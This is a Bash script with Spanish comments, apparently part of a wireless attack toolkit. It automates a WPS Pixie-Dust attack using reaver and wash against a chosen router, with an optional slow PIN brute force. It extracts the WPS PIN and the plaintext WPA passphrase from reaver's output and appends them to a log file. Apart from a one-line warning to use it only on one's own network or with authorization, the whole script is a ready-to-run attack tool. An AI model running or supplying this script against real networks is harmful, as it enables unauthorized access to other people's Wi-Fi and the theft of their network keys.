#!/usr/bin/env bash
# =============================================================================
#  06-wps.sh — Ataque WPS Pixie-Dust (y PIN) con reaver
# =============================================================================
#  Muchos routers caseros dejan WPS activo. Si es vulnerable a Pixie-Dust, en
#  SEGUNDOS saca el PIN WPS y, con él, la CLAVE WPA EN TEXTO PLANO — sin crackear
#  nada ni esperar handshakes. Es de los ataques más contundentes y rápidos.
#
#  - Pixie-Dust (offline, rápido): aprovecha routers con generación débil de
#    nonces (Ralink, Broadcom, Realtek viejos…).
#  - Si no cae por Pixie, queda la opción de bruteforce de PIN (lento, horas).
#
#  !!  Solo contra tu red o con autorización.  !!
#  Uso:   sudo bash 06-wps.sh [--brute]      (--brute = además PIN bruteforce)
# =============================================================================
DIR="$(cd "$(dirname "$0")" && pwd)"; source "$DIR/lib.sh"; need_root "$@"
BRUTE=0; for a in "$@"; do [ "$a" = "--brute" ] && BRUTE=1; done
RESLOG="$DIR/portal/wps-claves.log"

limpiar(){ pkill -f "reaver -i" 2>/dev/null; pkill -f "wash -i" 2>/dev/null; monitor_off "$IF_ATACA"; }
trap limpiar EXIT INT TERM

info "Objetivo: $SSID ($BSSID) canal $CANAL"
monitor_on "$IF_ATACA" "$CANAL"

# --- ¿El objetivo tiene WPS activo? -----------------------------------------
info "Comprobando WPS en el objetivo (wash, 8s)…"
WASH=$(timeout 8 wash -i "$IF_ATACA" -c "$CANAL" 2>/dev/null)
echo "$WASH" | grep -iq "$BSSID" \
  && { echo "$WASH" | grep -i "$BSSID"; ok "WPS visible en el objetivo."; } \
  || warn "No vi WPS anunciado en $BSSID (puede estar bloqueado/apagado). Intento igual…"

# --- Pixie-Dust --------------------------------------------------------------
info "Lanzando PIXIE-DUST contra $SSID… (si es vulnerable, cae en segundos)"
OUT="$(mktemp)"
reaver -i "$IF_ATACA" -b "$BSSID" -c "$CANAL" -K 1 -N -vv 2>&1 | tee "$OUT"

PIN=$(grep -aoE "WPS PIN: '?[0-9]+'?" "$OUT" | grep -oE "[0-9]+" | tail -1)
PSK=$(grep -aoE "WPA PSK: '.*'" "$OUT" | sed "s/.*WPA PSK: '//; s/'$//" | tail -1)

guardar(){ echo "$(date '+%F %T')  red='$SSID'  bssid='$BSSID'  WPS_PIN='${PIN:-?}'  WPA_PSK='${PSK:-?}'" >> "$RESLOG"
           ok "Guardado en $RESLOG"; }

if [ -n "$PSK" ] || [ -n "$PIN" ]; then
  echo; ok "================= ¡ÉXITO WPS! ================="
  ok "  Red:       $SSID ($BSSID)"
  ok "  WPS PIN:   ${PIN:-?}"
  ok "  CLAVE WPA: ${PSK:-?}"
  guardar
  rm -f "$OUT"; exit 0
fi

warn "No cayó por Pixie-Dust (router no vulnerable o WPS bloqueado)."
if [ "$BRUTE" = 1 ]; then
  warn "Probando BRUTEFORCE de PIN (esto puede tardar HORAS; Ctrl+C para parar)…"
  reaver -i "$IF_ATACA" -b "$BSSID" -c "$CANAL" -vv 2>&1 | tee "$OUT"
  PIN=$(grep -aoE "WPS PIN: '?[0-9]+'?" "$OUT" | grep -oE "[0-9]+" | tail -1)
  PSK=$(grep -aoE "WPA PSK: '.*'" "$OUT" | sed "s/.*WPA PSK: '//; s/'$//" | tail -1)
  { [ -n "$PSK" ] || [ -n "$PIN" ]; } && { ok "¡ÉXITO por bruteforce! PIN=$PIN PSK=$PSK"; guardar; }
else
  warn "Si quieres intentar PIN bruteforce (lento):  sudo bash $DIR/06-wps.sh --brute"
fi
rm -f "$OUT"
